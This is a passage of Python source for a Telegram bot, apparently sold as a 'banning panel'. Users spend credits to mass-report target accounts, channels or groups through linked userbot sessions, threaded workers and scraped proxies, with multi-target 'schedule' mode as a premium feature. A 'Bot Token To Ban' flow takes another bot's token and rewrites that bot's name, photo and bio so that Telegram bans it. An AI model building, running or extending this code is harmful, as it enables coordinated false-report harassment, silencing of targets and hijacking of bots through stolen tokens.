#  CHECK JOIN callback
# ══════════════════════════════════════════════════════════════

@dp.callback_query(F.data == "check_join")
async def check_join(cb: CallbackQuery):
    await safe_answer(cb)
    uid        = cb.from_user.id
    not_joined = await check_force_join(uid)
    if not_joined:
        await safe_edit(
            cb,
            f"❌ <b>{sc('Still not joined all channels.')}</b>\n{sc('Join them then press the button again.')}",
            force_join_kb(not_joined),
        )
    else:
        db   = get_db()
        user = get_user(db, uid)
        # Auto-unlock if referrals_required == 0
        if not user["unlocked"] and uid not in ADMIN_IDS:
            needed = db["settings"]["referrals_required"]
            if needed == 0 or user["referrals"] >= needed:
                user["unlocked"] = True
                save_user(db, uid, user)
        name = cb.from_user.first_name or "User"
        await safe_edit(cb, START_TEXT(name), menu_kb())


# ══════════════════════════════════════════════════════════════
#  MAIN MENU CALLBACKS
# ══════════════════════════════════════════════════════════════

@dp.callback_query(F.data == "nav_menu")
async def nav_menu(cb: CallbackQuery):
    await safe_answer(cb)
    uid = cb.from_user.id
    db  = get_db()
    if db["settings"].get("bot_locked") and uid not in ADMIN_IDS:
        await safe_edit(cb,
            f"🔒 <b>{sc('BOT IS LOCKED')}</b>\n\n"
            f"<i>{sc('The bot is currently under maintenance.')}</i>\n\n"
            f"📢 {sc('Check our channel for updates:')}\n{SUPPORT_CHANNEL}",
            InlineKeyboardMarkup(inline_keyboard=[
                [Btn(text="📢 ᴜᴘᴅᴀᴛᴇꜱ ᴄʜᴀɴɴᴇʟ ↗", url=SUPPORT_CHANNEL, style="primary")],
            ])
        )
        return
    # original nav_menu continues below (safe_answer already called above):
    uid  = cb.from_user.id
    name = cb.from_user.first_name or "User"
    db   = get_db()
    user = get_user(db, uid)
    show_daily  = can_claim_daily(user, db)
    start_media = db["settings"].get("start_media", {"type": "", "file_id": ""})
    start_video = db["settings"].get("start_video_id", "")
    # if media is set, delete old message and send fresh
    mtype   = start_media.get("type", "")
    file_id = start_media.get("file_id", "")
    if (mtype and file_id) or start_video:
        try:
            await cb.message.delete()
        except Exception:
            pass
        sent_m = False
        if mtype and file_id:
            try:
                if mtype == "video":
                    await cb.message.answer_video(video=file_id, caption=START_TEXT(name), parse_mode="HTML", reply_markup=menu_kb(show_daily))
                elif mtype == "photo":
                    await cb.message.answer_photo(photo=file_id, caption=START_TEXT(name), parse_mode="HTML", reply_markup=menu_kb(show_daily))
                elif mtype == "sticker":
                    await cb.message.answer_sticker(sticker=file_id)
                    await cb.message.answer(START_TEXT(name), parse_mode="HTML", reply_markup=menu_kb(show_daily))
                elif mtype == "animation":
                    await cb.message.answer_animation(animation=file_id, caption=START_TEXT(name), parse_mode="HTML", reply_markup=menu_kb(show_daily))
                elif mtype == "document":
                    await cb.message.answer_document(document=file_id, caption=START_TEXT(name), parse_mode="HTML", reply_markup=menu_kb(show_daily))
                else:
                    await cb.message.answer(START_TEXT(name), parse_mode="HTML", reply_markup=menu_kb(show_daily))
                sent_m = True
            except Exception:
                pass
        elif start_video and not sent_m:
            try:
                await cb.message.answer_video(video=start_video, caption=START_TEXT(name), parse_mode="HTML", reply_markup=menu_kb(show_daily))
                sent_m = True
            except Exception:
                pass
        if not sent_m:
            await cb.message.answer(START_TEXT(name), parse_mode="HTML", reply_markup=menu_kb(show_daily))
        return
    await safe_edit(cb, START_TEXT(name), menu_kb(show_daily))


@dp.callback_query(F.data == "nav_report")
async def nav_report(cb: CallbackQuery):
    """Shows the Banning Panel with 2 options: Report or Bot Token To Ban."""
    await safe_answer(cb)
    uid = cb.from_user.id

    not_joined = await check_force_join(uid)
    if not_joined:
        await safe_edit(cb, f"📌 <b>{sc('Join required channels:')}</b>", force_join_kb(not_joined))
        return

    db   = get_db()
    user = get_user(db, uid)

    if not user["unlocked"] and uid not in ADMIN_IDS:
        needed = db["settings"]["referrals_required"]
        done   = user["referrals"]
        # Auto-unlock if admin set referrals_required to 0 or already met
        if needed == 0 or done >= needed:
            user["unlocked"] = True
            save_user(db, uid, user)
        else:
            me       = await bot.get_me()
            ref_link = f"https://t.me/{me.username}?start={uid}"
            await safe_edit(
                cb,
                f"🔒 <b>{sc('BOT LOCKED')}</b>\n"
                f"┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
                f"{sc('Invite')} <b>{needed - done}</b> {sc('more friend(s) to unlock.')}\n\n"
                f"👥  <b>{sc('Referrals')}</b>  »  <code>{done}/{needed}</code>\n\n"
                f"🔗 <b>{sc('Your Link:')}</b>\n<code>{ref_link}</code>",
                InlineKeyboardMarkup(inline_keyboard=[
                    [Btn(text=f"📤 {sc('Share Link')}", url=f"https://t.me/share/url?url={ref_link}", style="success")],
                    [Btn(text=f"🏠 {sc('Back to Menu')}", callback_data="nav_menu", style="primary")],
                ]),
            )
            return

    db   = get_db()
    cpr  = db["settings"]["credits_per_report"]
    ctb  = db["settings"].get("credits_per_token_ban", 20)
    await safe_edit(
        cb,
        f"☠️ <b>{sc('BANNING PANEL')}</b>\n"
        f"┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
        f"💳  <b>{sc('Your Credits')}</b>       »  <code>{user['credits']}</code>\n\n"
        f"─────────────────────────\n"
        f"☠️  <b>{sc('Report')}</b>              »  <code>{cpr} cr/report</code>\n"
        f"🤖  <b>{sc('Bot Token To Ban')}</b>    »  <code>{ctb} cr/use</code>\n"
        f"─────────────────────────\n\n"
        f"👇 <b>{sc('Choose method:')}</b>",
        banning_panel_kb(),
    )


@dp.callback_query(F.data == "nav_mass_report")
async def nav_mass_report(cb: CallbackQuery, state: FSMContext):
    """Original mass-report flow."""
    await safe_answer(cb)
    uid = cb.from_user.id

    db   = get_db()
    user = get_user(db, uid)
    cpr  = db["settings"]["credits_per_report"]

    # ── ACCOUNT CHECK ────────────────────────────────────────────────────────
    if uid not in ADMIN_IDS:
        if is_premium(uid, db):
            # premium user: can use all sessions in the bot
            linked = _get_all_report_sessions(uid, db)
            if not linked:
                await safe_edit(
                    cb,
                    f"💎 <b>{sc('PREMIUM — NO ACCOUNTS AVAILABLE')}</b>\n"
                    f"┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
                    f"{sc('Bot pe abhi koi global account nahi hai. Admin se contact karo.')}\n\n"
                    f"📞 <b>Admin:</b> {ADMIN_USERNAME}",
                    InlineKeyboardMarkup(inline_keyboard=[
                        [Btn(text=f"💬 {sc('Contact Admin')}", url=f"https://t.me/{ADMIN_USERNAME.lstrip('@')}", style="success")],
                        [Btn(text=f"📱 {sc('Add My Own Account')}", callback_data="nav_link_account", style="primary")],
                        [Btn(text=f"🏠 {sc('Back to Menu')}", callback_data="nav_menu", style="primary")],
                    ]),
                )
                return
        else:
            # normal user: only own linked sessions
            linked = _get_linked_sessions(uid, db)
            if not linked:
                if not PYROGRAM_OK:
                    await safe_edit(cb,
                        f"❌ <b>{sc('Pyrogram not installed')}</b>\n\n"
                        f"<code>pip install pyrogram tgcrypto</code>", back_kb())
                    return
                # Show 2-option choice: Login with Phone OR Buy Premium
                await safe_edit(
                    cb,
                    f"☠️ <b>{sc('BANNING PANEL — ACCOUNT REQUIRED')}</b>\n"
                    f"┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
                    f"⚠️ {sc('Reporting ke liye minimum 1 Telegram account link karna zaroori hai.')}\n\n"
                    f"📱 <b>{sc('Option 1')}:</b> {sc('Apna Telegram number login karo — free hai!')}\n"
                    f"💎 <b>{sc('Option 2')}:</b> {sc('Premium lo aur bot ke sab accounts use karo!')}\n\n"
                    f"<i>🔒 {sc('Login ke baad reporting automatically shuru ho jaayegi.')}</i>",
                    InlineKeyboardMarkup(inline_keyboard=[
                        [Btn(text=f"📱 {sc('Login with Phone Number')}", callback_data="mass_report_login_phone", style="success")],
                        [Btn(text=f"💎 {sc('Buy Premium for Reporting')}", callback_data="nav_buy_credits", style="primary")],
                        [Btn(text=f"🏠 {sc('Back to Menu')}", callback_data="nav_menu", style="primary")],
                    ]),
                )
                return
    else:
        linked = _get_linked_sessions(uid, db)
    # ────────────────────────────────────────────────────────────────────────

    if user["credits"] < cpr and uid not in ADMIN_IDS:
        await safe_edit(
            cb,
            f"❌ <b>{sc('INSUFFICIENT CREDITS')}</b>\n"
            f"┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
            f"💳  <b>{sc('Balance')}</b>   »  <code>{user['credits']}</code>\n"
            f"💰  <b>{sc('Required')}</b>  »  <code>{cpr}</code> {sc('per report')}\n\n"
            f"─────────────────────────\n"
            f"👥 <i>{sc('Refer friends to earn credits!')}</i>",
            InlineKeyboardMarkup(inline_keyboard=[
                [Btn(text=f"💳 {sc('Buy Credits')}",  callback_data="nav_buy_credits", style="success")],
                [Btn(text=f"👥 {sc('Referral')}",     callback_data="nav_refer", style="primary")],
                [Btn(text=f"🏠 {sc('Back to Menu')}", callback_data="nav_menu", style="primary")],
            ]),
        )
        return

    if sessions.get(uid, {}).get("running"):
        await safe_edit(
            cb,
            f"⚠️ <b>{sc('SESSION ACTIVE')}</b>\n"
            f"┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
            f"{sc('A session is already running.')}\n{sc('Stop it first to start a new one.')}",
            InlineKeyboardMarkup(inline_keyboard=[
                [Btn(text=f"📊 {sc('View Status')}",  callback_data="nav_status", style="primary")],
                [Btn(text=f"🏠 {sc('Back to Menu')}", callback_data="nav_menu", style="primary")],
            ]),
        )
        return

    await safe_edit(
        cb,
        f"☠️ <b>{sc('BANNING PANEL')}</b>\n"
        f"┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
        f"💳  <b>{sc('Your Credits')}</b>  »  <code>{user['credits']}</code>\n"
        f"💀  <b>{sc('Reports left')}</b>  »  <code>{user['credits'] // cpr}</code>\n\n"
        "─────────────────────────\n"
        f"🎯 <b>{sc('Enter target:')}</b>\n"
        "<code>@username</code>  ·  <code>username</code>  ·  <code>123456789</code>  ·  <code>-100123456789</code>\n"
        f"<i>{sc('Username, User ID, Channel ID, or GC ID')}</i>\n\n"
        f"⭐ <b>{sc('Username se sabse better response milta hai')}</b>\n"
        f"<code>@username</code> — <b>{sc('Most Recommended')}</b> ✅",
        back_kb(),
    )
    await state.set_state(ReportState.waiting_username)


@dp.callback_query(F.data == "nav_schedule_report")
async def nav_schedule_report(cb: CallbackQuery, state: FSMContext):
    """Multi-target report flow — PREMIUM only."""
    await safe_answer(cb)
    uid = cb.from_user.id
    db   = get_db()
    user = get_user(db, uid)
    cpr  = db["settings"]["credits_per_report"]

    # ── PREMIUM GATE ────────────────────────────────────────────────────────
    if not is_premium(uid, db):
        await safe_edit(
            cb,
            f"💎 <b>{sc('PREMIUM FEATURE')}</b>\n\n"
            f"{sc('Schedule Report (Multi-Target) sirf')} <b>{sc('Premium Users')}</b> {sc('ke liye hai.')}\n\n"
            f"💳 {sc('Premium lene ke liye admin se contact karo.')}",
            back_kb(),
        )
        return
    # ────────────────────────────────────────────────────────────────────────

    # ── ACCOUNT REQUIRED ────────────────────────────────────────────────────
    linked_s = _get_linked_sessions(uid, db)
    if not linked_s and uid not in ADMIN_IDS:
        await safe_edit(
            cb,
            f"📱 <b>{sc('ACCOUNT REQUIRED')}</b>\n\n"
            f"{sc('Report karne ke liye pehle apna Telegram account link karo.')}\n"
            f"<i>{sc('Menu → 📱 Link My Account')}</i>",
            InlineKeyboardMarkup(inline_keyboard=[
                [Btn(text=f"📱 {sc('Link My Account')}", callback_data="nav_link_account", style="primary")],
                [Btn(text=f"🏠 {sc('Back')}", callback_data="nav_menu", style="primary")],
            ]),
        )
        return
    # ────────────────────────────────────────────────────────────────────────

    if user["credits"] < cpr and uid not in ADMIN_IDS:
        await safe_edit(
            cb,
            f"❌ <b>{sc('INSUFFICIENT CREDITS')}</b>\n\n"
            f"💳 {sc('Balance:')} <code>{user['credits']}</code>\n"
            f"💰 {sc('Required:')} <code>{cpr}</code> {sc('per target')}",
            back_kb(),
        )
        return

    if sessions.get(uid, {}).get("running"):
        await safe_edit(
            cb,
            f"⚠️ <b>{sc('SESSION ACTIVE')}</b>\n\n"
            f"{sc('Pehle current session stop karo.')}",
            InlineKeyboardMarkup(inline_keyboard=[
                [Btn(text=f"📊 {sc('View Status')}", callback_data="nav_status", style="primary")],
                [Btn(text=f"🏠 {sc('Back')}",        callback_data="nav_menu",   style="primary")],
            ]),
        )
        return

    max_targets = user["credits"] // cpr if cpr else 1
    await safe_edit(
        cb,
        f"🎯 <b>{sc('SCHEDULE REPORT — MULTI-TARGET')}</b>\n"
        f"┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
        f"💳 <b>{sc('Credits')}</b>   »  <code>{user['credits']}</code>\n"
        f"🎯 <b>{sc('Max targets')}</b>  »  <code>{max_targets}</code> {sc('(based on credits)')}\n\n"
        "─────────────────────────\n"
        f"📝 <b>{sc('Usernames bhejo (comma ya newline se separate):')}</b>\n"
        f"<code>username1, username2, @username3, 123456789, -100987654</code>\n\n"
        f"<i>{sc('Bot ek ek karke sab ko report karega.')}</i>",
        back_kb(),
    )
    await state.set_state(ReportState.waiting_multi)


@dp.message(ReportState.waiting_multi)
async def got_multi_targets(msg: Message, state: FSMContext):
    """Handle multi-target report list."""
    uid = msg.from_user.id
    raw = msg.text.strip() if msg.text else ""
    if not raw:
        await msg.answer(f"❌ {sc('Kuch usernames bhejo.')}")
        return

    await state.clear()
    db   = get_db()
    user = get_user(db, uid)
    cpr  = db["settings"]["credits_per_report"]

    if is_banned(uid, db):
        await msg.answer(f"🚫 {sc('You are banned.')}", parse_mode="HTML", reply_markup=back_kb())
        return

    # parse targets
    import re as _re
    def _norm_target(t: str) -> str:
        t = t.strip()
        # Keep numeric IDs as-is (including negative channel IDs like -100...)
        if t.lstrip("-").isdigit():
            return t
        return t.lstrip("@")
    targets_raw = [_norm_target(t) for t in _re.split(r'[,\n]+', raw) if t.strip()]
    targets_raw = [t for t in targets_raw if t]

    if not targets_raw:
        await msg.answer(f"❌ {sc('Valid usernames bhejo.')}", reply_markup=back_kb())
        return

    if uid not in ADMIN_IDS and user["credits"] < cpr * len(targets_raw):
        affordable = user["credits"] // cpr if cpr else 0
        if affordable == 0:
            await msg.answer(f"❌ {sc('Credits khatam!')}", parse_mode="HTML", reply_markup=back_kb())
            return
        targets_raw = targets_raw[:affordable]
        await msg.answer(
            f"⚠️ <b>{sc('Credits limited — only')}</b> <code>{affordable}</code> {sc('targets scheduled.')}\n\n"
            f"💳 {sc('Balance:')} <code>{user['credits']}</code>  |  💰 {sc('Cost/target:')} <code>{cpr}</code>",
            parse_mode="HTML",
        )

    # check premium for cooldown bypass
    is_prem = is_premium(uid, db)
    if db["settings"].get("cooldown_enabled") and uid not in ADMIN_IDS and not is_prem:
        cd_secs   = db["settings"].get("cooldown_seconds", 3600)
        last_ts   = user.get("last_report_ts", 0)
        elapsed   = int(time.time()) - last_ts
        remaining = cd_secs - elapsed
        if remaining > 0:
            mins = remaining // 60
            secs = remaining % 60
            await msg.answer(
                f"⏱ <b>{sc('COOLDOWN ACTIVE')}</b>\n\n"
                f"⌛ {sc('Wait')} <b>{mins}m {secs}s</b>",
                parse_mode="HTML", reply_markup=back_kb(),
            )
            return

    # filter protected
    protected_list = db["settings"].get("protected_targets", [])
    blocked = [t for t in targets_raw if is_protected(t, protected_list)]
    targets  = [t for t in targets_raw if not is_protected(t, protected_list)]

    reply_parts = []
    if blocked:
        reply_parts.append(f"🛡 {sc('Protected (skipped):')} " + ", ".join(fmt_target(b) for b in blocked))
    if not targets:
        await msg.answer(
            f"🛡 <b>{sc('ALL TARGETS PROTECTED')}</b>\n\n" + "\n".join(reply_parts),
            parse_mode="HTML", reply_markup=back_kb(),
        )
        return

    status_msg = await msg.answer(
        f"⏳ <b>{sc('SCHEDULE REPORT — INITIALIZING')}</b>\n"
        f"┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
        f"🎯 <b>{sc('Targets:')}</b> <code>{len(targets)}</code>\n"
        + ("\n".join(f"  • <code>{fmt_target(t)}</code>" for t in targets[:10]))
        + (f"\n  <i>... +{len(targets)-10} more</i>" if len(targets) > 10 else "")
        + f"\n\n🌐 <i>{sc('Fetching proxies...')}</i>",
        parse_mode="HTML",
    )

    _proxy_enabled = db["settings"].get("proxy_sources_enabled", {"http": True, "socks4": True, "socks5": True})
    try:
        proxies = await asyncio.wait_for(
            asyncio.get_event_loop().run_in_executor(None, lambda: fetch_proxies(_proxy_enabled)),
            timeout=22   # phase 1 ~6s + phase 2 ~15s + 1s buffer
        )
    except asyncio.TimeoutError:
        proxies = {"http": [], "socks4": [], "socks5": []}
    total_p = sum(len(v) for v in proxies.values())

    # Continue even with 0 proxies — userbots will handle it
    if total_p == 0:
        proxies = {"http": [], "socks4": [], "socks5": []}

    # record timestamp & daily count
    user["last_report_ts"] = int(time.time())
    user["daily_used"]     = user.get("daily_used", 0) + 1
    save_user(db, uid, user)

    # launch one session per target sequentially using a background task
    asyncio.create_task(_run_schedule_report(uid, targets, proxies, status_msg.chat.id, status_msg.message_id))

    uname_display = msg.from_user.username or msg.from_user.first_name or str(uid)
    await send_log(
        f"🎯 <b>{sc('SCHEDULE REPORT STARTED')}</b>\n"
        f"👤 @{uname_display} <code>({uid})</code>\n"
        f"🎯 {sc('Targets:')} <code>{', '.join('@'+t for t in targets)}</code>\n"
        f"🌐 {sc('Proxies:')} <code>{total_p}</code>"
    )


async def _run_schedule_report(uid: int, targets: list[str], proxies: dict, chat_id: int, status_msg_id: int):
    """Background task: report each target one by one."""
    db  = get_db()
    cpr = db["settings"]["credits_per_report"]
    results = {}

    for i, target in enumerate(targets):
        db   = get_db()
        user = get_user(db, uid)
        if user["credits"] < cpr and uid not in ADMIN_IDS:
            results[target] = "no_credits"
            break

        sessions[uid] = {
            "running":         True,
            "success":         0,
            "failed":          0,
            "overloaded":      0,
            "username":        target,
            "initial_credits": user["credits"],
        }

        # update status message
        try:
            done_text = "\n".join(
                f"  {'✅' if v=='done' else '❌' if v=='no_credits' else '🛡'} <code>{fmt_target(t)}</code>"
                for t, v in results.items()
            )
            await bot.edit_message_text(
                chat_id=chat_id,
                message_id=status_msg_id,
                text=(
                    f"🎯 <b>{sc('SCHEDULE REPORT')}</b>\n"
                    f"┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
                    f"📍 {sc('Current:')} <code>{fmt_target(target)}</code>  [{i+1}/{len(targets)}]\n"
                    f"💳 {sc('Credits:')} <code>{user['credits']}</code>\n\n"
                    + (f"─ {sc('Done:')}\n{done_text}\n" if done_text else "")
                    + f"\n⏳ <i>{sc('Reporting in progress...')}</i>"
                ),
                parse_mode="HTML",
                reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                    [Btn(text=f"⏹ {sc('Stop All')}", callback_data=f"stop_{uid}", style="danger")],
                ]),
            )
        except Exception:
            pass

        # launch threads
        for _ in range(5):   # fewer threads per target for schedule mode
            Thread(target=report_worker, args=(uid, target, proxies), daemon=True).start()

        # wait for session to finish (max 120s per target)
        waited = 0
        s = sessions[uid]
        while s.get("running") and waited < 120:
            await asyncio.sleep(2)
            waited += 2

        results[target] = "done"

    # final summary
    done_text = "\n".join(
        f"  {'✅' if v=='done' else '❌' if v=='no_credits' else '🛡'} <code>{fmt_target(t)}</code>"
        for t, v in results.items()
    )
    try:
        await bot.edit_message_text(
            chat_id=chat_id,
            message_id=status_msg_id,
            text=(
                f"✅ <b>{sc('SCHEDULE REPORT COMPLETE')}</b>\n"
                f"┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
                f"{done_text}"
            ),
            parse_mode="HTML",
            reply_markup=back_kb(),
        )
    except Exception:
        pass


@dp.callback_query(F.data == "nav_token_ban")
async def nav_token_ban(cb: CallbackQuery, state: FSMContext):
    """Bot Token To Ban flow entry."""
    await safe_answer(cb)
    uid  = cb.from_user.id
    db   = get_db()
    user = get_user(db, uid)
    ctb  = db["settings"].get("credits_per_token_ban", 20)

    if not user["unlocked"] and uid not in ADMIN_IDS:
        needed   = db["settings"]["referrals_required"]
        done     = user["referrals"]
        me       = await bot.get_me()
        ref_link = f"https://t.me/{me.username}?start={uid}"
        await safe_edit(
            cb,
            f"🔒 <b>{sc('BOT LOCKED')}</b>\n\n"
            f"{sc('Invite')} <b>{needed - done}</b> {sc('more friends to unlock.')}\n\n"
            f"🔗 <code>{ref_link}</code>",
            back_kb(),
        )
        return

    if user["credits"] < ctb and uid not in ADMIN_IDS:
        await safe_edit(
            cb,
            f"❌ <b>{sc('INSUFFICIENT CREDITS')}</b>\n"
            f"┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
            f"💳  <b>{sc('Balance')}</b>   »  <code>{user['credits']}</code>\n"
            f"💰  <b>{sc('Required')}</b>  »  <code>{ctb}</code> {sc('credits')}\n\n"
            f"👥 <i>{sc('Refer friends to earn credits!')}</i>",
            InlineKeyboardMarkup(inline_keyboard=[
                [Btn(text=f"💳 {sc('Buy Credits')}", callback_data="nav_buy_credits", style="success")],
                [Btn(text=f"🏠 {sc('Back')}", callback_data="nav_report", style="primary")],
            ]),
        )
        return

    await safe_edit(cb, TOKEN_BAN_TEXT(ctb, user["credits"]), back_kb())
    await state.set_state(TokenBanState.waiting_token)


@dp.message(TokenBanState.waiting_token)
async def got_token_for_ban(msg: Message, state: FSMContext):
    """Handle the bot token sent by user for token ban."""
    await state.clear()
    uid   = msg.from_user.id
    token = msg.text.strip()

    if not token or ":" not in token:
        await msg.answer(
            f"❌ <b>{sc('INVALID TOKEN FORMAT')}</b>\n\n"
            f"{sc('Format hona chahiye:')}\n"
            f"<code>1234567890:AAExampleTokenHere</code>",
            parse_mode="HTML", reply_markup=back_kb(),
        )
        return

    db   = get_db()
    user = get_user(db, uid)
    ctb  = db["settings"].get("credits_per_token_ban", 20)

    if user["credits"] < ctb and uid not in ADMIN_IDS:
        await msg.answer(
            f"❌ <b>{sc('Insufficient credits.')}</b>",
            parse_mode="HTML", reply_markup=back_kb(),
        )
        return

    wait = await msg.answer(
        f"⏳ <b>{sc('PROCESSING TOKEN BAN')}</b>\n"
        f"┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
        f"🤖 <i>{sc('Verifying token...')}</i>\n"
        f"🔄 <i>{sc('Changing bot name + pic...')}</i>",
        parse_mode="HTML",
    )

    _me = await bot.get_me()
    our_username = _me.username or "SoonBanBot"
    result = await do_token_ban_async(token, our_username)

    if not result["ok"]:
        await wait.edit_text(
            f"❌ <b>{sc('TOKEN BAN FAILED')}</b>\n"
            f"┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
            f"<code>{result.get('error', 'Unknown error')}</code>\n\n"
            f"<i>{sc('Token invalid ya bot already banned hai.')}</i>",
            parse_mode="HTML", reply_markup=back_kb(),
        )
        return

    # deduct credits
    bot_username = result.get("bot_username", "unknown")
    name_set     = result.get("name_set", "?")
    bio_set      = result.get("bio", f"Ban By @{our_username}")

    if uid not in ADMIN_IDS:
        user["credits"] = max(0, user["credits"] - ctb)
        save_user(db, uid, user)

    uname_display = msg.from_user.username or msg.from_user.first_name or str(uid)
    await send_log(
        f"🤖 <b>{sc('TOKEN BAN EXECUTED')}</b>\n"
        f"👤 @{uname_display} <code>({uid})</code>\n"
        f"🎯 Target Bot: <code>@{bot_username}</code>\n"
        f"📛 Name: <code>{name_set}</code>\n"
        f"📝 Bio: <code>{bio_set}</code>\n"
        f"🖼️ Photo: Telegram Logo\n"
        f"💳 Credits deducted: <b>{ctb}</b>"
    )

    await wait.edit_text(
        f"✅ <b>{sc('TOKEN BAN EXECUTED!')}</b>\n"
        f"┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
        f"🤖  <b>{sc('Target Bot')}</b>   »  <code>@{bot_username}</code>\n"
        f"📛  <b>{sc('Name Set')}</b>     »  <code>{name_set}</code>\n"
        f"🖼️  <b>{sc('Photo')}</b>        »  <code>Telegram Logo ✓</code>\n"
        f"📝  <b>{sc('Bio Set')}</b>      »  <code>{bio_set}</code>\n"
        f"💳  <b>{sc('Credits Left')}</b> »  <code>{user['credits']}</code>\n\n"
        f"─────────────────────────\n"
        f"⚡ <i>{sc('Naam + pic + bio change ho gaya.')}\n"
        f"{sc('Telegram report ke baad ban ho jaayega.')}</i>",
        parse_mode="HTML",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [Btn(text=f"🤖 {sc('Ban Another')}", callback_data="nav_token_ban", style="danger")],
            [Btn(text=f"🏠 {sc('Back to Menu')}", callback_data="nav_menu", style="primary")],
        ]),
    )


@dp.callback_query(F.data == "nav_status")
async def nav_status(cb: CallbackQuery):
    await safe_answer(cb)
    uid  = cb.from_user.id
    s    = sessions.get(uid)
    db   = get_db()
    user = get_user(db, uid)
    cpr  = db["settings"]["credits_per_report"]

    # ── Linked accounts block ────────────────────────────────
    linked = _get_linked_sessions(uid, db)
    if linked:
        acc_lines = "\n".join(
            f"  {i+1}. <code>{a.get('phone', '?')}</code>"
            for i, a in enumerate(linked)
        )
        acc_block = (
            f"\n\n─────────────────────────\n"
            f"📱 <b>{sc('Linked Accounts')}</b>  »  <code>{len(linked)}</code>\n"
            f"{acc_lines}"
        )
    else:
        acc_block = (
            f"\n\n─────────────────────────\n"
            f"📱 <b>{sc('Linked Accounts')}</b>  »  <code>0</code>\n"
            f"<i>{sc('Koi account link nahi hai.')}</i>"
        )
    # ────────────────────────────────────────────────────────

    if not s:
        await safe_edit(
            cb,
            f"📊 <b>{sc('MY STATS')}</b>\n"
            "┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
            f"📨  <b>{sc('Total Reports')}</b>  »  <code>{user['total_reports']}</code>\n"
            f"💳  <b>{sc('Credits')}</b>        »  <code>{user['credits']}</code>\n"
            f"👥  <b>{sc('Referrals')}</b>      »  <code>{user['referrals']}</code>"
            f"{acc_block}\n\n"
            "─────────────────────────\n"
            f"ℹ️ <i>{sc('No active session right now.')}</i>",
            InlineKeyboardMarkup(inline_keyboard=[
                [Btn(text=f"☠️ {sc('Start Reporting')}", callback_data="nav_report", style="danger")],
                [Btn(text=f"📱 {sc('Manage Accounts')}",  callback_data="nav_link_account", style="primary")],
                [Btn(text=f"🏠 {sc('Back to Menu')}",    callback_data="nav_menu", style="primary")],
            ]),
        )
        return
    await safe_edit(cb, LIVE_TEXT(s, user["credits"], cpr), live_kb(uid))


@dp.callback_query(F.data == "nav_credits")
async def nav_credits(cb: CallbackQuery):
    await safe_answer(cb)
    uid  = cb.from_user.id
    db   = get_db()
    user = get_user(db, uid)
    me   = await bot.get_me()
    ref_link = f"https://t.me/{me.username}?start={uid}"
    name     = cb.from_user.first_name or "User"
    cpr      = db["settings"]["credits_per_report"]
    await safe_edit(
        cb,
        PROFILE_TEXT(uid, name, user["credits"], user["referrals"], user["total_reports"], user["unlocked"], cpr),
        profile_kb(ref_link),
    )


@dp.callback_query(F.data == "nav_refer")
async def nav_refer(cb: CallbackQuery):
    await safe_answer(cb)
    uid      = cb.from_user.id
    db       = get_db()
    user     = get_user(db, uid)
    me       = await bot.get_me()
    ref_link = f"https://t.me/{me.username}?start={uid}"
    needed   = db["settings"]["referrals_required"]
    done     = user["referrals"]
    await safe_edit(cb, REFER_TEXT(uid, done, needed, user["credits"], ref_link), refer_kb(ref_link))


@dp.callback_query(F.data == "nav_stop")
async def nav_stop(cb: CallbackQuery):
    await safe_answer(cb)
    uid = cb.from_user.id
    s   = sessions.get(uid)
    if not s or not s.get("running"):
        await safe_edit(
            cb,
            f"ℹ️ <b>{sc('NO ACTIVE SESSION')}</b>\n"
            f"┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
            f"{sc('Koi session chal nahi raha abhi.')}",
            back_kb(),
        )
        return
    s["running"] = False
    db   = get_db()
    user = get_user(db, uid)
    cpr  = db["settings"]["credits_per_report"]
    await safe_edit(cb, LIVE_TEXT(s, user["credits"], cpr), back_kb())


@dp.callback_query(F.data == "nav_promo")
async def nav_promo(cb: CallbackQuery, state: FSMContext):
    await safe_answer(cb)
    await safe_edit(
        cb,
        PROMO_TEXT() + "\n\n🎟 <b>Apna code bhejo neeche:</b>",
        back_kb(),
    )
    await state.set_state(UserState.redeem_code)


@dp.callback_query(F.data == "nav_buy_credits")
async def nav_buy_credits(cb: CallbackQuery):
    await safe_answer(cb)
    await safe_edit(cb, BUY_CREDITS_TEXT(), buy_kb())


# ── USER REDEEM CODE ──────────────────────────────────────────

@dp.message(UserState.redeem_code)
async def user_redeem(msg: Message, state: FSMContext):
    await state.clear()
    uid  = msg.from_user.id
    code = msg.text.strip().upper()
    db   = get_db()
    codes = db.get("redeem_codes", {})

    if code not in codes:
        await msg.answer(
            f"❌ <b>{sc('INVALID CODE')}</b>\n"
            f"┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
            f"<code>{code}</code> {sc('is not a valid redeem code.')}\n"
            f"{sc('Check the code and try again.')}",
            parse_mode="HTML", reply_markup=back_kb(),
        )
        return

    entry = codes[code]
    if str(uid) in entry.get("used_by", []):
        await msg.answer(
